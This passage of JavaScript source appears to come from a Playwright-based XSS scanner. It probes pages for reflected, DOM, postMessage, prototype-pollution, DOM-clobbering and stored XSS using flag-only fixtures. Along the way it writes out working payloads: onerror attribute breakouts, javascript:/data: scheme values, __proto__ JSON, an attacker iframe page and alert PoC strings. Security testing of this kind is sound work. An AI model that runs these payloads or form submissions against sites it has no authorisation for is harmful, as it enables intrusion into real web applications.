          consoleErrors: best.capture.consoleErrors, pageErrors: best.capture.pageErrors,
          network: best.capture.network.slice(0, 10),
          note: obs.executed
            ? `Harmless ${best.fixture.context} fixture executed in page origin (window.__xssExec flag only; no network/cookie access).`
            : obs.elementParsed
              ? `Markup parsed but execution did not fire${cspAssessment.blocksInlineScript ? ' — CSP blocks inline handlers (' + cspAssessment.grade + ')' : ''}: HTML Injection, XSS unproven.`
              : 'Execution fixtures not parsed in any context; no XSS evidence.',
        };
        const saved = await this.saveEvidence(`reflected-exec-${param.name}-${execMarker}`, evidence, best.page);
        record({
          category: 'REFLECTED XSS', classification, parameter: paramLabel(param), url: rawUrl,
          proofType: evidence.proofType,
          evidence: obs.executed
            ? `Chromium execution proof (${best.fixture.context} context): harmless fixture fired in page origin (flag-only, no exfiltration)`
            : obs.elementParsed
              ? `Chromium: markup parsed but script execution blocked/unproven${cspAssessment.blocksInlineScript ? ' (CSP blocks inline handlers)' : ''} — not XSS-confirmed`
              : 'Chromium: execution fixtures not parsed in any context (absent/escaped)',
          detail: evidence, evidenceFiles: saved, pocUrl: (best.fixture.raw ? urlWithRawParam : urlWithParam)(rawUrl, param, best.fixture.probe.replace(/window\.__xssExec=[^;"' ]+/g, "alert('XSS')")).href,
        });
        await best.page.close().catch(() => {});
      }

      // --- DOM XSS: fragment source variants — markup probe, attribute
      // breakout for template-assembled sinks (' onerror='FLAG), and
      // script-src gadget schemes (data: plain/base64, case-variant).
      {
        const marker = generateMarker('HEMKEL_BROWSER_DOM');
        const flag = `window.__xssExec=(window.__xssExec||[]);window.__xssExec.push('${marker}')`;
        const attrFlag = `__xssExec=[${parseInt(marker.slice(-8), 16)}];//`;
        const variants = [
          { name: 'markup', hash: encodeURIComponent(execProbe(marker)) },
          { name: 'attr-breakout-single', hash: `x'onerror='${attrFlag}` },
          { name: 'attr-breakout-double', hash: `x"onerror="${attrFlag}` },
          { name: 'attr-breakout-unquoted', hash: `x/onerror=${attrFlag}` },
          { name: 'script-src-data', hash: `data:text/plain,${flag}` },
          { name: 'script-src-data-b64', hash: `data:text/html;base64,${Buffer.from(`<script>${flag}<\/script>`).toString('base64')}` },
          { name: 'script-src-case', hash: `Https://127.0.0.1.invalid/${marker}.js` },
        ];
        let best = null;
        for (const variant of variants) {
          const testUrl = new URL(rawUrl);
          testUrl.hash = variant.hash;
          const { page, capture } = await this.openPage(context);
          try {
            await page.goto(testUrl.href, { waitUntil: 'load' }).catch(() => {});
            await page.waitForTimeout(300);
            const obs = await observePage(page, marker);
            const sinkHit = obs.evidence.sinkWrites.find((w) => w.value.includes(marker));
            const rank = obs.executed ? 3 : (sinkHit && obs.elementParsed) ? 2 : sinkHit ? 1 : 0;
            if (!best || rank > best.rank) {
              if (best) await best.page.close().catch(() => {});
              best = { rank, obs, sinkHit, variant: variant.name, url: testUrl.href, capture, page };
              if (obs.executed) break;
            } else await page.close().catch(() => {});
          } catch { await page.close().catch(() => {}); }
        }
        if (best) {
          const { obs, sinkHit, capture } = best;
          const classification = obs.executed ? 'CONFIRMED'
            : sinkHit ? 'POTENTIAL' : 'FALSE POSITIVE';
          const evidence = {
            marker, url: best.url, variant: best.variant, variantsExecuted: variants.length,
            source: 'location.hash',
            proofType: obs.executed ? 'execution' : sinkHit ? 'sink' : 'none',
            executed: Boolean(obs.executed), reachability, csp: cspAssessment,
            sinkWrites: obs.evidence.sinkWrites, elementParsed: obs.elementParsed,
            mutations: obs.evidence.mutations.length, domSnippet: obs.domSnippet,
            consoleErrors: capture.consoleErrors, pageErrors: capture.pageErrors,
            network: capture.network.slice(0, 10),
          };
          record({
            category: 'DOM XSS', classification, parameter: 'fragment (DOM source)', url: rawUrl,
            proofType: evidence.proofType,
            evidence: classification === 'CONFIRMED'
              ? `Chromium source-to-sink execution confirmed: location.hash ${best.variant} fixture reached ${sinkHit?.sink ?? 'sink'} and executed (flag-only)`
              : classification === 'POTENTIAL'
                ? `Chromium: fragment ${best.variant} marker reached ${sinkHit.sink} but execution unproven${cspAssessment.blocksInlineScript ? ' (CSP blocks inline handlers)' : ''}`
                : 'Chromium: no fragment variant (markup/attr-breakout/script-src) carried the marker to a sink',
            detail: evidence, evidenceFiles: await this.saveEvidence(`dom-${marker}`, evidence, best.page),
          });
          await best.page.close().catch(() => {});
        }
      }

      // --- Path-based XSS: no parameter needed. Path segment / hash route
      // fixtures (flag-only) for servers reflecting pathname and SPA code
      // reading location.pathname/hash into a sink. Once per origin (plan
      // gate), capped variants, reflection gate via marker observation.
      if (plan.pathFixtures !== false) {
        const marker = generateMarker('HEMKEL_BROWSER_PATH');
        const probe = execProbe(marker);
        const variants = pathFixtureUrls(rawUrl, probe);
        let best = null;
        for (const variantUrl of variants) {
          const { page, capture } = await this.openPage(context);
          try {
            await page.goto(variantUrl, { waitUntil: 'load' }).catch(() => {});
            await page.waitForTimeout(250);
            const obs = await observePage(page, marker);
            const sinkHit = obs.evidence.sinkWrites.find((w) => w.value.includes(marker));
            const rank = obs.executed ? 3 : obs.elementParsed ? 2 : obs.markerInHtml ? 1 : 0;
            if (!best || rank > best.rank) {
              if (best) await best.page.close().catch(() => {});
              best = { rank, obs, sinkHit, url: variantUrl, capture, page };
              if (obs.executed) break;
            } else await page.close().catch(() => {});
          } catch { await page.close().catch(() => {}); }
        }
        if (best) {
          const classification = best.obs.executed ? 'CONFIRMED'
            : best.obs.elementParsed ? 'POTENTIAL' : 'FALSE POSITIVE';
          const evidence = {
            marker, probe, url: best.url, variantsExecuted: variants.length,
            executed: Boolean(best.obs.executed), elementParsed: best.obs.elementParsed,
            markerInHtml: best.obs.markerInHtml,
            proofType: best.obs.executed ? 'execution' : best.obs.elementParsed ? 'markup-only' : 'none',
            sinkWrites: best.obs.evidence.sinkWrites.filter((w) => w.value.includes(marker)),
            csp: cspAssessment, consoleErrors: best.capture.consoleErrors,
            network: best.capture.network.slice(0, 10),
            note: 'Path/hash fixture variants are flag-only; CONFIRMED requires execution in page origin.',
          };
          record({
            category: 'PATH XSS', classification, parameter: 'path segment', url: rawUrl,
            proofType: evidence.proofType,
            evidence: classification === 'CONFIRMED'
              ? `Chromium execution proof via path fixture ${best.url} (flag-only, no parameter needed)`
              : classification === 'POTENTIAL'
                ? `Chromium: path fixture markup parsed at ${best.url} but execution unproven${cspAssessment.blocksInlineScript ? ' (CSP blocks inline handlers)' : ''}`
                : 'Chromium: path/hash fixtures not reflected as markup (absent/encoded); no path XSS evidence',
            detail: evidence, evidenceFiles: await this.saveEvidence(`path-${marker}`, evidence, best.page),
          });
          await best.page.close().catch(() => {});
        }
      }

      // --- Adaptive tag/event: pairs that survived target filtering
      // (probed by scanner), interaction events dispatched synthetically.
      for (const pair of (plan.adaptivePairs ?? []).slice(0, 8)) {
        const param = (plan.getParams ?? [])[0];
        if (!param) break;
        const marker = generateMarker('HEMKEL_ADAPTIVE');
        const flag = `window.__xssExec=(window.__xssExec||[]);window.__xssExec.push('${marker}')`;
        const probe = `<${pair.tag} ${pair.event}="${flag}">x</${pair.tag}>`;
        const testUrl = urlWithParam(rawUrl, param, probe);
        const { page, capture } = await this.openPage(context);
        try {
          await page.goto(testUrl.href, { waitUntil: 'load' }).catch(() => {});
          await page.waitForTimeout(200);
          await page.evaluate(({ tag, event }) => {
            const el = document.querySelector(tag);
            if (el) {
              for (const type of [event.replace(/^on/, ''), 'contextmenu', 'mouseout', 'mouseover', 'click']) {
                el.dispatchEvent(new MouseEvent(type, { bubbles: true, cancelable: true }));
              }
              if (event === 'onfocus') el.focus?.();
            }
            window.dispatchEvent(new HashChangeEvent('hashchange'));
            window.dispatchEvent(new PopStateEvent('popstate'));
          }, pair).catch(() => {});
          await page.waitForTimeout(250);
          const obs = await observePage(page, marker);
          if (obs.executed || obs.elementParsed) record({
            category: 'REFLECTED XSS',
            classification: obs.executed ? 'CONFIRMED' : 'POTENTIAL',
            parameter: paramLabel(param), url: rawUrl,
            proofType: obs.executed ? 'execution' : 'markup-only',
            evidence: obs.executed
              ? `Chromium adaptive pair <${pair.tag} ${pair.event}> survived filtering and executed on dispatch (flag-only)`
              : `Chromium adaptive pair <${pair.tag} ${pair.event}> parsed but execution unproven on dispatch`,
            detail: { marker, pair, url: testUrl.href, executed: Boolean(obs.executed),
              pageErrors: capture.pageErrors, network: capture.network.slice(0, 10) },
            evidenceFiles: await this.saveEvidence(`adaptive-${pair.tag}-${pair.event}-${marker}`, { marker, pair }, page),
          });
          if (obs.executed) { await page.close().catch(() => {}); break; }
        } finally { await page.close().catch(() => {}); }
      }

      // --- Redirect-param javascript:/data: scheme + verified click
      for (const param of (plan.getParams ?? []).filter((x) => /redirect|return|next|url|continue|dest|target|goto/i.test(x.name)).slice(0, 2)) {
        const marker = generateMarker('HEMKEL_REDIRECT');
        const flag = `window.__xssExec=(window.__xssExec||[]);window.__xssExec.push('${marker}')`;
        for (const schemeProbe of [`javascript:${flag}`, `data:text/html,<script>${flag}<\/script>`]) {
          const testUrl = urlWithParam(rawUrl, param, schemeProbe);
          const { page, capture } = await this.openPage(context);
          try {
            await page.goto(testUrl.href, { waitUntil: 'load' }).catch(() => {});
            await page.waitForTimeout(250);
            // Click navigation elements the page rendered from the value.
            await page.evaluate(() => {
              for (const el of document.querySelectorAll('a[href^="javascript:"], a[href^="data:"], button, a')) {
                try { el.click(); } catch {}
              }
            }).catch(() => {});
            await page.waitForTimeout(300);
            const obs = await observePage(page, marker).catch(() => ({ executed: false }));
            if (obs.executed) {
              record({
                category: 'REDIRECT XSS', classification: 'CONFIRMED',
                parameter: paramLabel(param), url: rawUrl, proofType: 'execution',
                evidence: `Chromium: ${schemeProbe.split(':')[0]}: redirect value executed on navigation click (flag-only)`,
                detail: { marker, scheme: schemeProbe.split(':')[0], url: testUrl.href,
                  pageErrors: capture.pageErrors, network: capture.network.slice(0, 10) },
                evidenceFiles: await this.saveEvidence(`redirect-${param.name}-${marker}`, { marker }, page),
              });
              break;
            }
          } finally { await page.close().catch(() => {}); }
        }
      }

      // --- PostMessage: cross-origin attacker page (locally routed, offline)
      {
        const marker = generateMarker('HEMKEL_BROWSER_PM');
        const probe = execProbe(marker);
        const { page, capture } = await this.openPage(context);
        try {
          // Structured fuzz variants: many handlers ignore raw strings
          // but sink e.data.html / e.data.payload / array payloads.
          const pmSchema = surface.postMessage;
          const pmVariantList = postMessageVariants(pmSchema, probe);
          const pmVariants = pmVariantList.map((v) => v.value);
          attackerBody = `<html><body><iframe id="t" src="${rawUrl}"></iframe>
              <script>
                document.getElementById('t').addEventListener('load', () => {
                  const variants = ${JSON.stringify(pmVariants)};
                  variants.forEach((v, i) => setTimeout(() =>
                    document.getElementById('t').contentWindow.postMessage(v, '*'), 200 + i * 100));
                });
              </script></body></html>`;
          await page.goto('http://attacker.lab/', { waitUntil: 'load' }).catch(() => {});
          await page.waitForTimeout(350 + pmVariants.length * 110);
          const frame = page.frames().find((f) => f.url().startsWith(new URL(rawUrl).origin));
          let obs = { elementParsed: false, evidence: { sinkWrites: [], messages: [], mutations: [] } };
          if (frame) {
            obs = await frame.evaluate((m) => {
              const el = document.querySelector(`[data-xss-marker="${m}"]`);
              return {
                elementParsed: Boolean(el),
                executed: Array.isArray(window.__xssExec) && window.__xssExec.some((x) => String(x) === m || String(x) === m.slice(-8) || String(x) === String(parseInt(m.slice(-8), 16))),
                evidence: window.__xssEvidence ?? { sinkWrites: [], messages: [], mutations: [] },
                domSnippet: document.documentElement.outerHTML.slice(0, 400),
              };
            }, marker).catch(() => obs);
          }
          const msgHit = obs.evidence.messages?.some((m) => m.data.includes(marker));
          const sinkHit = obs.evidence.sinkWrites?.find((w) => w.value.includes(marker));
          const classification = (msgHit && obs.executed) ? 'CONFIRMED'
            : (msgHit && sinkHit) ? 'POTENTIAL' : 'FALSE POSITIVE';
          const evidence = {
            marker, probe, attackerOrigin: 'http://attacker.lab', targetUrl: rawUrl,
            variantsSent: pmVariantList.map((v) => v.label),
            schema: { properties: pmSchema.properties, discriminators: pmSchema.discriminators,
              expectsJson: pmSchema.expectsJson, expectsArray: pmSchema.expectsArray },
            messagesReceived: obs.evidence.messages ?? [], sinkWrites: obs.evidence.sinkWrites ?? [],
            elementParsed: obs.elementParsed, executed: Boolean(obs.executed),
            proofType: obs.executed ? 'execution' : msgHit ? 'message-received' : 'none',
            originAnalysis, csp: cspAssessment, consoleErrors: capture.consoleErrors,
            network: capture.network.slice(0, 10),
            note: 'Attacker page fulfilled locally via request routing; no external traffic.',
          };
          domChains.push({ source: 'postMessage', sink: sinkHit?.sink ?? null, executed: Boolean(obs.executed), variants: pmVariantList.length });
          const saved = await this.saveEvidence(`postmessage-${marker}`, evidence, page);
          record({
            category: 'POSTMESSAGE XSS', classification, parameter: 'window message', url: rawUrl,
            proofType: evidence.proofType,
            evidence: classification === 'CONFIRMED'
              ? `Chromium cross-origin postMessage schema[${pmSchema.properties.join(',') || 'generic'}] (origin http://attacker.lab) reached ${sinkHit?.sink ?? 'sink'} and executed (flag-only); origin validation: ${originAnalysis.classification}`
              : classification === 'POTENTIAL'
                ? `Chromium: cross-origin message received (origin validation: ${originAnalysis.classification}) but execution unproven`
                : `Chromium: cross-origin message did not reach a sink (origin validation: ${originAnalysis.classification})`,
            detail: evidence, evidenceFiles: saved,
          });
        } finally {
          await page.close().catch(() => {});
        }
      }

      // --- WebSocket -> DOM sink execution (lab)
      for (const ws of (plan.websockets ?? []).slice(0, 2)) {
        let wsUrl;
        try {
          wsUrl = ws.startsWith('ws') ? ws : new URL(ws, rawUrl).href.replace(/^http/, 'ws');
          if (new URL(wsUrl).hostname !== new URL(rawUrl).hostname) continue;
        } catch { continue; }
        const marker = generateMarker('HEMKEL_BROWSER_WS');
        const probe = execProbe(marker);
        const { page, capture } = await this.openPage(context);
        try {
          await page.goto(rawUrl, { waitUntil: 'load' }).catch(() => {});
          await page.waitForTimeout(400);
          await page.evaluate(({ url, data }) => new Promise((resolve) => {
            const sock = new WebSocket(url);
            sock.onopen = () => { sock.send(data); setTimeout(resolve, 600); };
            sock.onerror = () => resolve();
            setTimeout(resolve, 1500);
          }), { url: wsUrl, data: probe }).catch(() => {});
          await page.waitForTimeout(300);
          const obs = await observePage(page, marker);
          if (!obs.executed && !obs.elementParsed) continue;
          const classification = obs.executed ? 'CONFIRMED' : 'POTENTIAL';
          record({
            category: 'WEBSOCKET XSS', classification, parameter: `ws:${new URL(wsUrl).pathname}`, url: rawUrl,
            proofType: obs.executed ? 'execution' : 'none',
            evidence: obs.executed
              ? 'Chromium execution proof: WebSocket message reached DOM sink and executed harmless fixture (flag-only)'
              : 'Chromium: WebSocket fixture did not execute in page DOM',
            detail: { marker, probe, wsUrl, executed: Boolean(obs.executed), domSnippet: obs.domSnippet,
              consoleErrors: capture.consoleErrors, network: capture.network.slice(0, 10) },
            evidenceFiles: await this.saveEvidence(`ws-${marker}`, { marker, wsUrl, executed: Boolean(obs.executed) }, page),
          });
        } finally { await page.close().catch(() => {}); }
      }

      // --- CSS Injection: marker custom-property rule via style-ish params
      const cssParams = plan.getParams ?? []; // execute CSS fixture on every parameter
      for (const param of cssParams.slice(0, 3)) {
        const marker = generateMarker('HEMKEL_BROWSER_CSS');
        const probe = `body{--xss-marker:${marker}}`;
        const testUrl = urlWithParam(rawUrl, param, probe);
        const { page, capture } = await this.openPage(context);
        try {
          await page.goto(testUrl.href, { waitUntil: 'load' }).catch(() => {});
          await page.waitForTimeout(200);
          const obs = await observePage(page, marker);
          const classification = obs.computedMarker === marker ? 'CONFIRMED'
            : obs.markerInHtml ? 'POTENTIAL' : 'FALSE POSITIVE';
          const evidence = {
            marker, probe, url: testUrl.href, parameter: paramLabel(param),
            computedMarker: obs.computedMarker, markerInHtml: obs.markerInHtml,
            proofType: classification === 'CONFIRMED' ? 'computed-style' : 'none', csp: cspAssessment,
            consoleErrors: capture.consoleErrors, network: capture.network.slice(0, 10),
          };
          const saved = await this.saveEvidence(`css-${param.name}-${marker}`, evidence, page);
          record({
            category: 'CSS INJECTION', classification, parameter: paramLabel(param), url: rawUrl,
            proofType: evidence.proofType,
            evidence: classification === 'CONFIRMED'
              ? 'Chromium computed style: injected --xss-marker custom property applied to body (CSS rule injection proven)'
              : classification === 'POTENTIAL'
                ? 'Chromium: marker present in document but computed style not applied'
                : 'Chromium: CSS marker rule not applied',
            detail: evidence, evidenceFiles: saved,
          });
        } finally { await page.close().catch(() => {}); }
      }


      // --- Prototype Pollution -> sink chain: __proto__/constructor
      // variants via query + hash; CONFIRMED only when pollution reaches
      // a sink and executes, polluted-only is POTENTIAL. Always cleaned.
      {
        const marker = generateMarker('HEMKEL_PP');
        const probe = execProbe(marker);
        const variants = pollutionVectors(rawUrl, probe)
          .map((v) => [v.label, v.url]);
        let best = null;
        for (const [label, variantUrl] of variants) {
          const testUrl = new URL(variantUrl);
          const { page } = await this.openPage(context);
          try {
            await page.goto(testUrl.href, { waitUntil: 'load' }).catch(() => {});
            await page.waitForTimeout(250);
            await page.evaluate(() => {
              for (const el of document.querySelectorAll('button,[role="button"]')) {
                try { el.click(); } catch {}
              }
            }).catch(() => {});
            await page.waitForTimeout(250);
            const state = await page.evaluate((m) => {
              const polluted = String(({}).xssMarker ?? '').includes(m);
              const executed = Array.isArray(window.__xssExec) && window.__xssExec.includes(m);
              const sinkHit = (window.__xssEvidence?.sinkWrites ?? []).some((w) => w.value.includes(m));
              try { delete Object.prototype.xssMarker; } catch {}
              return { polluted, executed, sinkHit };
            }, marker).catch(() => ({ polluted: false, executed: false, sinkHit: false }));
            if (!best || (state.executed && !best.state.executed) || (state.polluted && !best.state.polluted)) {
              best = { label, url: testUrl.href, state };
            }
            if (state.executed) break;
          } finally { await page.close().catch(() => {}); }
        }
        if (!best?.state.executed) {
          // JSON body vector + in-page merge gadget (lodash/jQuery/custom):
          // pollute through the library the page itself ships, then trigger.
          const { page } = await this.openPage(context);
          try {
            await page.goto(rawUrl, { waitUntil: 'load' }).catch(() => {});
            await page.waitForTimeout(250);
            const state = await page.evaluate(async ({ probe, marker }) => {
              const payload = JSON.parse(`{"__proto__":{"xssMarker":${JSON.stringify(probe)}}}`);
              try {
                await fetch(location.pathname, { method: 'POST',
                  headers: { 'content-type': 'application/json' },
                  body: JSON.stringify(payload) });
              } catch {}
              try { if (window._?.merge) window._.merge({}, payload); } catch {}
              try { if (window._?.defaultsDeep) window._.defaultsDeep({}, payload); } catch {}
              try { if (window.$?.extend) window.$.extend(true, {}, payload); } catch {}
              try { if (typeof window.merge === 'function') window.merge({}, payload); } catch {}
              try { if (typeof window.deepMerge === 'function') window.deepMerge({}, payload); } catch {}
              for (const el of document.querySelectorAll('button,[role="button"]')) {
                try { el.click(); } catch {}
              }
              window.dispatchEvent(new HashChangeEvent('hashchange'));
              await new Promise((r) => setTimeout(r, 300));
              const polluted = String(({}).xssMarker ?? '').includes(probe.slice(0, 24))
                || String(({}).xssMarker ?? '').length > 0;
              const executed = Array.isArray(window.__xssExec) && window.__xssExec.includes(marker);
              const sinkHit = (window.__xssEvidence?.sinkWrites ?? []).some((w) => w.value.includes(marker));
              try { delete Object.prototype.xssMarker; } catch {}
              return { polluted, executed, sinkHit };
            }, { probe, marker }).catch(() => ({ polluted: false, executed: false, sinkHit: false }));
            if (state.executed || (state.polluted && !best?.state.polluted)) {
              best = { label: 'json-body/merge-gadget', url: rawUrl, state };
            }
          } finally { await page.close().catch(() => {}); }
        }
        domChains.push({ source: 'prototype-pollution', sink: best?.state.sinkHit ? 'sink' : null,
          executed: Boolean(best?.state.executed), variant: best?.label ?? null,
          gadgets: surface.mergeGadgets });
        const classification = best?.state.executed ? 'CONFIRMED'
          : best?.state.polluted ? 'POTENTIAL' : 'FALSE POSITIVE';
        record({
          category: 'PROTOTYPE POLLUTION', classification,
          parameter: `query:__proto__ (${best?.label ?? 'none'})`, url: rawUrl,
          proofType: best?.state.executed ? 'execution' : best?.state.polluted ? 'prototype-mutation' : 'none',
          evidence: classification === 'CONFIRMED'
            ? `Chromium: ${best.label} polluted Object.prototype and reached sink, flag executed (cleaned up)`
            : classification === 'POTENTIAL'
              ? `Chromium: ${best.label} polluted Object.prototype (cleaned up) but no sink execution proven`
              : 'Chromium: Object.prototype not polluted by __proto__/constructor/hash variants',
          detail: { marker, variant: best?.label, url: best?.url, gadgets: surface.mergeGadgets, ...best?.state }, evidenceFiles: null,
        });
      }

      // --- DOM Clobbering (deep): nested config reads a.b.c shadowed by
      // named elements (form/fieldset/input chains, anchor/img), then
      // re-trigger handlers/init. CONFIRMED only on flag execution.
      {
        const deepCandidates = clobberCandidatesDeep(domCode);
        if (deepCandidates.length) {
          const marker = generateMarker('HEMKEL_CLOBBER');
          const probe = execProbe(marker);
          const { page } = await this.openPage(context);
          try {
            await page.goto(rawUrl, { waitUntil: 'load' }).catch(() => {});
            await page.waitForTimeout(200);
            const planted = await page.evaluate(({ candidates, probe }) => {
              const done = [];
              const seenFirst = new Set();
              const mkInput = (name) => {
                const input = document.createElement('input');
                input.name = name; input.value = probe; return input;
              };
              // Deepest candidate per first name wins: duplicate id/name
              // elements turn named access into an HTMLCollection and
              // break the chain (document.app.settings -> undefined).
              const byFirst = new Map();
              for (const cand of candidates) {
                const prev = byFirst.get(cand.parts[0]);
                if (!prev || cand.parts.length > prev.parts.length) byFirst.set(cand.parts[0], cand);
              }
              for (const cand of byFirst.values()) {
                try {
                  const [first, ...rest] = cand.parts;
                  if (seenFirst.has(first)) continue;
                  seenFirst.add(first);
                  const form = document.createElement('form');
                  form.id = first; form.name = first;
                  const inputNames = new Set(['html', 'value', 'url', 'src', 'href', 'content', 'template']);
                  // a.b.value: input[name=b] is the chain (fieldset
                  // named access does not expose its controls in Chrome).
                  if (rest.length === 1 || (rest.length === 2 && rest[1] === 'value')) {
                    inputNames.add(rest[0]);
                  }
                  for (const prop of inputNames) form.appendChild(mkInput(prop));
                  if (rest.length >= 3 || (rest.length === 2 && rest[1] !== 'value')) {
                    const fieldset = document.createElement('fieldset');
                    fieldset.name = rest[0];
                    const inner = new Set([rest[1], 'html', 'value', 'content', 'template']);
                    for (const prop of inner) fieldset.appendChild(mkInput(prop));
                    form.appendChild(fieldset);
                  }
                  document.body.appendChild(form);
                  done.push(cand.path);
                } catch {}
              }
              return done;
                        }, { candidates: deepCandidates, probe }).catch(() => []);
            await page.evaluate(() => {
              for (const el of document.querySelectorAll('button,[role="button"]')) {
                try { el.click(); } catch {}
              }
              for (const fn of ['init', 'render', 'main', 'start', 'boot']) {
                try { if (typeof window[fn] === 'function') window[fn](); } catch {}
              }
              window.dispatchEvent(new HashChangeEvent('hashchange'));
              window.dispatchEvent(new PopStateEvent('popstate'));
              document.dispatchEvent(new Event('DOMContentLoaded'));
            }).catch(() => {});
            await page.waitForTimeout(300);
            const obs = await observePage(page, marker).catch(() => ({ executed: false }));
            const sinkHit = obs.evidence?.sinkWrites?.find((w) => w.value.includes(marker));
            domChains.push({ source: 'dom-clobbering', sink: sinkHit?.sink ?? null,
              executed: Boolean(obs.executed), candidates: deepCandidates.map((c) => c.path) });
            const classification = obs.executed ? 'CONFIRMED' : 'POTENTIAL';
            record({
              category: 'DOM CLOBBERING', classification,
              parameter: `named-access:${deepCandidates.map((c) => c.path).join(',')}`, url: rawUrl,
              proofType: obs.executed ? 'execution' : 'clobberable-read',
              evidence: obs.executed
                ? `Chromium: clobbered nested read(s) [${planted.join(', ')}] via named access reached sink, flag executed`
                : `Chromium: page reads clobberable global/config [${deepCandidates.map((c) => c.path).join(', ')}]; planted named elements, sink execution unproven`,
              detail: { marker, candidates: deepCandidates, planted, executed: Boolean(obs.executed) },
              evidenceFiles: null,
            });
          } finally { await page.close().catch(() => {}); }
        }
      }


      // --- DOM input-fill: inject EVERY input column on the page (all
      // frames, all text-like types, textarea, select, contenteditable),
      // click EVERY button, check execution. No 3-input/3-button cap:
      // a vulnerable 4th field behind a 4th button must still be found.
      {
        const marker = generateMarker('HEMKEL_DOMINPUT');
        const INPUT_SELECTOR = 'input:not([type="hidden"]):not([type="submit"]):not([type="button"])'
          + ':not([type="checkbox"]):not([type="radio"]):not([type="file"]):not([type="image"])'
          + ':not([type="reset"]), textarea, select, [contenteditable]:not([contenteditable="false"])';
        const BUTTON_SELECTOR = 'button, input[type="submit"], input[type="button"], [role="button"]';
        const { page } = await this.openPage(context);
        try {
          await page.goto(rawUrl, { waitUntil: 'load' }).catch(() => {});
          const collect = async (selector) => {
            const handles = [];
            for (const frame of page.frames()) {
              for (const h of await frame.$$(selector).catch(() => [])) handles.push(h);
            }
            return handles;
          };
          const describe = async (inputs) => Promise.all(inputs.map((input) => input.evaluate((el) => ({
            tag: el.tagName.toLowerCase(),
            type: el.getAttribute('type') || (el.isContentEditable ? 'contenteditable' : el.tagName.toLowerCase()),
            name: el.getAttribute('name') || el.id || '(unnamed)',
          })).catch(() => ({ tag: '?', type: '?', name: '(detached)' }))));
          const inject = async (input, probe) => {
            const filled = await input.fill(probe, { timeout: 1000 }).then(() => true).catch(() => false);
            if (!filled) {
              await input.evaluate((el, v) => {
                if (el.tagName === 'SELECT') {
                  const opt = document.createElement('option');
                  opt.value = v; opt.textContent = v; el.appendChild(opt); el.value = v;
                } else if (el.isContentEditable) el.textContent = v;
                else {
                  const setter = Object.getOwnPropertyDescriptor(
                    el.tagName === 'TEXTAREA' ? HTMLTextAreaElement.prototype : HTMLInputElement.prototype, 'value')?.set;
                  if (setter) setter.call(el, v); else el.value = v;
                }
              }, probe).catch(() => {});
            }
            await input.evaluate((el) => {
              for (const type of ['input', 'change', 'keyup']) {
                el.dispatchEvent(new Event(type, { bubbles: true }));
              }
            }).catch(() => {});
          };
          const executedAnywhere = async () => {
            for (const frame of page.frames()) {
              const hit = await frame.evaluate((m) => Array.isArray(window.__xssExec)
                && window.__xssExec.includes(m), marker).catch(() => false);
              if (hit) return true;
            }
            return false;
          };
          const firstInputs = await collect(INPUT_SELECTOR);
          if (firstInputs.length) {
            const inputFields = await describe(firstInputs);
            let executedFixture = null;
            let buttonsClicked = 0;
            let fixturesTried = 0;
            for (const fixture of contextFixtures(marker)) {
              fixturesTried += 1;
              // Re-query every round: clicks may navigate or re-render the DOM.
              if (page.url() !== rawUrl) await page.goto(rawUrl, { waitUntil: 'load' }).catch(() => {});
              for (const input of await collect(INPUT_SELECTOR)) await inject(input, fixture.raw ? fixture.probe.replace(/%20/g, ' ') : fixture.probe);
              for (const b of await collect(BUTTON_SELECTOR)) {
                if (await b.click({ timeout: 200 }).then(() => true).catch(() => false)) buttonsClicked += 1;
              }
              await page.waitForTimeout(80);
              if (await executedAnywhere()) { executedFixture = fixture.context; break; }
            }
            await page.waitForTimeout(100);
            const obs = await observePage(page, marker);
            const executed = obs.executed || Boolean(executedFixture);
            record({
              category: 'DOM XSS', classification: executed ? 'CONFIRMED' : obs.markerInHtml ? 'POTENTIAL' : 'FALSE POSITIVE',
              parameter: 'dom:input', url: rawUrl, proofType: executed ? 'execution' : 'none',
              evidence: executed ? `Chromium: typed ${executedFixture} fixture into all ${inputFields.length} input columns, clicked, flag executed. Payload: ${execProbe(marker)} Popup PoC: <svg onload=alert('XSS')>`
                : `Chromium: input-fill probe did not execute (${inputFields.length} input columns x ${fixturesTried} fixtures)`,
              detail: { marker, inputsTested: inputFields.length, inputFields, buttonsClicked, fixturesTried },
              evidenceFiles: null,
            });
          }
        } finally { await page.close().catch(() => {}); }
      }
      // --- Stored XSS: only with explicit form submission (lab/authorized)
      if (plan.submitForms) {
        for (const form of (plan.forms ?? []).filter((f) => f.method === 'post').slice(0, 3)) {
          const marker = generateMarker('HEMKEL_BROWSER_STORED');
          const probe = execProbe(marker);
          const { page, capture } = await this.openPage(context);
          try {
            await page.goto(rawUrl, { waitUntil: 'load' }).catch(() => {});
            const action = new URL(form.action === '(self)' ? rawUrl : form.action, rawUrl).href;
            const data = {};
            for (const field of form.fields ?? []) {
              if (field.name && field.name !== '(unnamed)') data[field.name] = field.type === 'hidden' ? (field.value ?? '') : probe;
            }
            await page.evaluate(async ({ action, data }) => {
              const body = new URLSearchParams(data);
              await fetch(action, { method: 'POST', headers: { 'content-type': 'application/x-www-form-urlencoded' }, body });
            }, { action, data }).catch(() => {});
            await page.goto(rawUrl, { waitUntil: 'load' }).catch(() => {});
            await page.waitForTimeout(250);
            const obs = await observePage(page, marker);
            const classification = obs.executed ? 'CONFIRMED'
              : obs.elementParsed ? 'POTENTIAL'
              : obs.markerInText ? 'FALSE POSITIVE' : 'POTENTIAL';
            const evidence = {
              marker, probe, formAction: action, fields: Object.keys(data),
              elementParsed: obs.elementParsed, markerInText: obs.markerInText,
              executed: Boolean(obs.executed),
              proofType: obs.executed ? 'execution' : obs.elementParsed ? 'markup-only' : 'none',
              csp: cspAssessment,
              domSnippet: obs.domSnippet, consoleErrors: capture.consoleErrors,
              network: capture.network.slice(0, 10),
            };
            const saved = await this.saveEvidence(`stored-${marker}`, evidence, page);
            record({
              category: 'STORED XSS', classification, parameter: `form:${form.action}`, url: rawUrl,
              proofType: evidence.proofType,
            evidence: classification === 'CONFIRMED'
                ? 'Chromium: stored harmless fixture executed on revisit (flag-only)'
                : obs.elementParsed
                  ? 'Chromium: stored markup re-rendered as element but execution unproven (HTML Injection level)'
                  : classification === 'FALSE POSITIVE'
                    ? 'Chromium: stored marker re-rendered only as escaped text'
                    : 'Chromium: stored marker not observed on revisit surface',
              detail: evidence, evidenceFiles: saved,
            });
          } finally { await page.close().catch(() => {}); }
        }
      }

      // --- Runtime DOM taint: unique marker per source, planted where
      // that source actually lives, sink hooks observe the exact
      // source->sink chain. CONFIRMED only on flag execution.
      if (plan.domEngine !== false) {
        const detected = new Set(surface.sources);
        const paramNames = [...new Set((plan.getParams ?? []).map((x) => x.name))].slice(0, 3);
